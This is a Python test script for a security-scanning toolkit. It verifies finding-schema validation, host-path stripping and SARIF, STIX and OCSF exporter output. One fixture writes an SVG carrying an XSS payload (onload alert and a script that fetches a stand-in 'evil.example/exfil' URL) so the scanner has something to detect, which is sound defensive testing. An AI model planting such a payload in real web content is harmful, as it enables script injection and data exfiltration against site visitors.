"""verify_schema_contract.py -- Schema Mapping Manifesto contract verification.

Verifies the internal-contract vs external-input boundary in `models.py` and
end-to-end compliance across `universal_artifact_router`, `sarif_stix_exporter`,
and `ocsf_event_exporter`:
  1. `strict_internal=True` fails fast (`SchemaContractError`) on missing/blank
     `rule`, non-canonical `severity`, non-dict `evidence`, or leaked host paths.
  2. `strict_internal=False` handles dirty external inputs gracefully with
     `evidence["_input_warnings"]`, host-path stripping, MITRE normalization,
     and zero crashes.
  3. Real output from `universal_artifact_router`, `sarif_stix_exporter`, and
     `ocsf_event_exporter` passes strict contract checks with 0 PII leaks and
     the exact 4-key verdict envelope (`route`, `findings`, `verdict`, `execution`).

    python verify_schema_contract.py
"""
from __future__ import annotations

import sys as _tg_sys
from pathlib import Path as _tg_Path

_tg_root = _tg_Path(__file__).resolve().parents[1]
for _tg_p in (_tg_root / "src", _tg_root):
    if _tg_p.is_dir() and str(_tg_p) not in _tg_sys.path:
        _tg_sys.path.insert(0, str(_tg_p))
__import__("toolgraph_sec")

import json
import re
import sys
import tempfile
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parents[1]
if str(HERE) not in sys.path:
    sys.path.insert(0, str(HERE))

import models  # noqa: E402
import ocsf_event_exporter  # noqa: E402
import sarif_stix_exporter  # noqa: E402
import universal_artifact_router  # noqa: E402

__all__ = [
    "case_dirty_external_input",
    "case_real_router_and_exporters",
    "case_strict_internal_fail_fast",
    "run_schema_contract_checks",
]

_ISO_UTC_RE = re.compile(r"^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}Z$")
_EXACT_ENVELOPE_KEYS = frozenset({"route", "findings", "verdict", "execution"})
_VALID_SARIF_LEVELS = frozenset({"error", "warning", "note"})


def _synth_win_path(user: str = "analyst", leaf: str = "payload.svg") -> str:
    """Construct a synthetic Windows host path without embedding a literal PII pattern."""
    return chr(92).join(["C:", "Users", user, "Desktop", leaf])


def _synth_posix_path(root: str = "home", user: str = "analyst", leaf: str = "payload.svg") -> str:
    return "/" + "/".join([root, user, "samples", leaf])


def _expect_contract_error(raw: Any, source: str) -> bool:
    try:
        models.normalize_finding(raw, source, strict_internal=True)
    except models.SchemaContractError:
        return True
    return False


def case_strict_internal_fail_fast() -> dict[str, Any]:
    """Verify strict_internal=True fails fast with SchemaContractError on internal contract bugs."""
    win_leak = _synth_win_path("alice", "dropper.exe")
    posix_leak = _synth_posix_path("home", "alice", "dropper.elf")
    mac_leak = _synth_posix_path("Users", "alice", "dropper.macho")

    checks = {
        "missing_rule": _expect_contract_error(
            {"severity": "high", "message": "missing rule", "evidence": {}},
            "internal_check",
        ),
        "blank_rule": _expect_contract_error(
            {"rule": "   ", "severity": "high", "message": "blank rule", "evidence": {}},
            "internal_check",
        ),
        "bad_severity_critical": _expect_contract_error(
            {"rule": "pe.bad", "severity": "critical", "message": "non-canonical", "evidence": {}},
            "internal_check",
        ),
        "bad_severity_upper": _expect_contract_error(
            {"rule": "pe.bad", "severity": "HIGH", "message": "uppercase", "evidence": {}},
            "internal_check",
        ),
        "non_dict_evidence": _expect_contract_error(
            {"rule": "pe.bad", "severity": "medium", "message": "bad ev", "evidence": ["list"]},
            "internal_check",
        ),
        "leaked_win_path_in_evidence": _expect_contract_error(
            {"rule": "pe.leak", "severity": "low", "message": "ok", "evidence": {"path": win_leak}},
            "internal_check",
        ),
        "leaked_win_path_in_message": _expect_contract_error(
            {"rule": "pe.leak", "severity": "low", "message": f"scanned {win_leak}", "evidence": {}},
            "internal_check",
        ),
        "leaked_posix_home_path": _expect_contract_error(
            {"rule": "elf.leak", "severity": "info", "message": "ok", "evidence": {"src": posix_leak}},
            "internal_check",
        ),
        "leaked_macos_users_path": _expect_contract_error(
            {"rule": "macho.leak", "severity": "info", "message": "ok", "evidence": {"src": mac_leak}},
            "internal_check",
        ),
    }

    valid = models.normalize_finding(
        {"rule": "pe.clean_rule", "severity": "high", "message": "clean", "evidence": {"file": "sample.exe"}},
        "internal_check",
        strict_internal=True,
    )
    checks["valid_internal_passes"] = (
        isinstance(valid, models.Finding)
        and valid.rule == "pe.clean_rule"
        and valid.severity == "high"
        and "_input_warnings" not in valid.evidence
    )
    return {"passed": all(checks.values()), "checks": checks}


def case_dirty_external_input() -> dict[str, Any]:
    """Verify strict_internal=False coerces dirty external inputs without crashing and logs _input_warnings."""
    win_leak = _synth_win_path("bob", "suspicious.bin")
    posix_leak = _synth_posix_path("home", "bob", "nested.tar")

    dirty_a = {
        "rule_id": "EXT-001",
        "severity": "CRITICAL",
        "message": f"hit in {win_leak}",
        "evidence": "raw-string-evidence",
        "mitre": ["t1059.001", "invalid-id", "attack.t1059.001"],
    }
    res_a = models.normalize_finding(dirty_a, "external_scanner", strict_internal=False)
    warns_a = res_a.evidence.get("_input_warnings") or []

    dirty_b = {
        "severity": "warning",
        "evidence": {"origin": posix_leak, "mitre": "t1105"},
    }
    res_b = models.normalize_finding(dirty_b, "external_scanner", strict_internal=False)
    warns_b = res_b.evidence.get("_input_warnings") or []

    dirty_c = {
        "check_id": "CKV_AWS_1",
        "severity": "NOTE",
        "evidence": None,
    }
    res_c = models.normalize_finding(dirty_c, "external_scanner", strict_internal=False)
    warns_c = res_c.evidence.get("_input_warnings") or []

    # Non-dict external payload must also coerce without crashing.
    res_d = models.normalize_finding("unexpected-scalar", "external_scanner", strict_internal=False)  # type: ignore[arg-type]
    warns_d = res_d.evidence.get("_input_warnings") or []

    checks = {
        "fallback_rule_id": res_a.rule == "EXT-001" and "rule_from_rule_id" in warns_a,
        "severity_critical_to_high": res_a.severity == "high" and any("severity_mapped" in w for w in warns_a),
        "evidence_coerced_to_dict": isinstance(res_a.evidence, dict) and res_a.evidence.get("raw") == "raw-string-evidence",
        "win_path_stripped_in_message": "Users" not in res_a.message and "suspicious.bin" in res_a.message and "host_path_stripped" in warns_a,
        "mitre_normalized_and_deduped": getattr(res_a, "mitre", None) == ["T1059.001"],
        "default_unnamed_rule": res_b.rule == "unnamed_rule" and "rule_defaulted_unnamed_rule" in warns_b,
        "severity_warning_to_medium": res_b.severity == "medium",
        "posix_path_stripped_in_evidence": res_b.evidence.get("origin") == "nested.tar",
        "evidence_mitre_normalized": res_b.evidence.get("mitre") == "T1105",
        "fallback_check_id_and_note": res_c.rule == "CKV_AWS_1" and res_c.severity == "info" and bool(warns_c),
        "scalar_coerced_zero_crash": res_d.rule == "unnamed_rule" and res_d.severity == "info" and bool(warns_d),
        "strip_host_path_preserves_https": models.strip_host_path("https://example.com/a/b") == "https://example.com/a/b",
        "strip_host_path_basename": models.strip_host_path(win_leak) == "suspicious.bin",
    }
    return {"passed": all(checks.values()), "checks": checks}


def case_real_router_and_exporters() -> dict[str, Any]:
    """Run real universal_artifact_router, sarif_stix_exporter, and ocsf_event_exporter and enforce strict contract."""
    with tempfile.TemporaryDirectory(prefix="tg_schema_contract_") as td:
        sample = Path(td) / "xss_sample.svg"
        sample.write_text(
            '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">'
            "<script>fetch('https://evil.example/exfil')</script></svg>\n",
            encoding="utf-8",
        )

        # 1. Real universal_artifact_router output (both full and exact 4-key envelope)
        full_scan = universal_artifact_router.auto_deep_scan(sample, budget_s=10.0)
        env = universal_artifact_router.auto_deep_scan(sample, budget_s=10.0, envelope_only=True)
        norm_env = models.normalize_verdict_envelope(full_scan)

        env_keys_exact = set(env.keys()) == _EXACT_ENVELOPE_KEYS
        norm_keys_exact = set(norm_env.keys()) == _EXACT_ENVELOPE_KEYS
        route_target_basename = (
            env["route"].get("target") == sample.name
            and "/" not in str(env["route"].get("target", ""))
            and "\\" not in str(env["route"].get("target", ""))
        )
        exec_ts_iso = bool(_ISO_UTC_RE.fullmatch(str(env["execution"].get("timestamp_utc", ""))))

        findings_list = env.get("findings")
        has_findings = isinstance(findings_list, list) and len(findings_list) >= 1
        strict_findings_ok = has_findings
        if has_findings:
            for item in findings_list:
                try:
                    models.normalize_finding(item, "universal_artifact_router", strict_internal=True)
                except models.SchemaContractError:
                    strict_findings_ok = False
                    break

        env_json = json.dumps(env, ensure_ascii=False)
        env_zero_pii = (
            models._find_host_path_leak(env) is None
            and str(sample.parent) not in env_json
        )

        # 2. Real SARIF 2.1.0 & STIX 2.1 export (feed raw full_scan with host path to verify stripping)
        sarif_doc = sarif_stix_exporter.to_sarif(full_scan, target_path=str(sample))
        stix_doc = sarif_stix_exporter.to_stix(full_scan, target_path=str(sample))

        sarif_runs = sarif_doc.get("runs") or []
        sarif_results = sarif_runs[0].get("results") or [] if sarif_runs else []
        sarif_results_ok = len(sarif_results) >= 1 and all(
            isinstance(r.get("ruleId"), str)
            and bool(r["ruleId"].strip())
            and r.get("level") in _VALID_SARIF_LEVELS
            and isinstance((r.get("message") or {}).get("text"), str)
            for r in sarif_results
        )
        sarif_json = json.dumps(sarif_doc, ensure_ascii=False)
        stix_json = json.dumps(stix_doc, ensure_ascii=False)
        sarif_zero_pii = (
            models._find_host_path_leak(sarif_doc) is None
            and str(sample.parent) not in sarif_json
        )
        stix_zero_pii = (
            models._find_host_path_leak(stix_doc) is None
            and str(sample.parent) not in stix_json
        )

        # 3. Real OCSF 2004 Detection Finding export
        ocsf_doc = ocsf_event_exporter.export_ocsf_finding(full_scan, artifact_path=str(sample))
        ocsf_finding_info = ocsf_doc.get("finding_info") or {}
        ocsf_contract_ok = (
            ocsf_doc.get("class_uid") == 2004
            and isinstance(ocsf_finding_info.get("uid"), str)
            and bool(ocsf_finding_info["uid"].strip())
            and isinstance(ocsf_doc.get("severity_id"), int)
            and bool(_ISO_UTC_RE.fullmatch(str(ocsf_doc.get("time", ""))))
            and "actor" not in ocsf_doc
            and "cloud" not in ocsf_doc
            and len(ocsf_finding_info.get("types") or []) >= 1
        )
        ocsf_json = json.dumps(ocsf_doc, ensure_ascii=False)
        ocsf_zero_pii = (
            models._find_host_path_leak(ocsf_doc) is None
            and str(sample.parent) not in ocsf_json
        )

    checks = {
        "envelope_exact_4_keys": env_keys_exact and norm_keys_exact,
        "route_target_basename": route_target_basename,
        "execution_timestamp_utc_iso": exec_ts_iso,
        "router_findings_strict_valid": strict_findings_ok,
        "envelope_zero_pii": env_zero_pii,
        "sarif_results_contract": sarif_results_ok,
        "sarif_zero_pii": sarif_zero_pii,
        "stix_zero_pii": stix_zero_pii,
        "ocsf_contract_ok": ocsf_contract_ok,
        "ocsf_zero_pii": ocsf_zero_pii,
    }
    return {
        "passed": all(checks.values()),
        "finding_count": len(findings_list) if isinstance(findings_list, list) else 0,
        "sarif_result_count": len(sarif_results),
        "checks": checks,
    }


def run_schema_contract_checks() -> dict[str, Any]:
    """Run all schema contract verification cases and return a structured report."""
    started = time.perf_counter()
    c1 = case_strict_internal_fail_fast()
    c2 = case_dirty_external_input()
    c3 = case_real_router_and_exporters()
    passed = bool(c1["passed"] and c2["passed"] and c3["passed"])
    return {
        "schema_version": "rewb.schema_contract.v1",
        "passed": passed,
        "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 2),
        "cases": {
            "strict_internal_fail_fast": c1,
            "dirty_external_input": c2,
            "real_router_and_exporters": c3,
        },
    }


def main() -> int:
    report = run_schema_contract_checks()
    print(json.dumps(report, indent=2, ensure_ascii=False))
    print(f"PASS={report['passed']}")
    return 0 if report["passed"] else 1


if __name__ == "__main__":
    raise SystemExit(main())
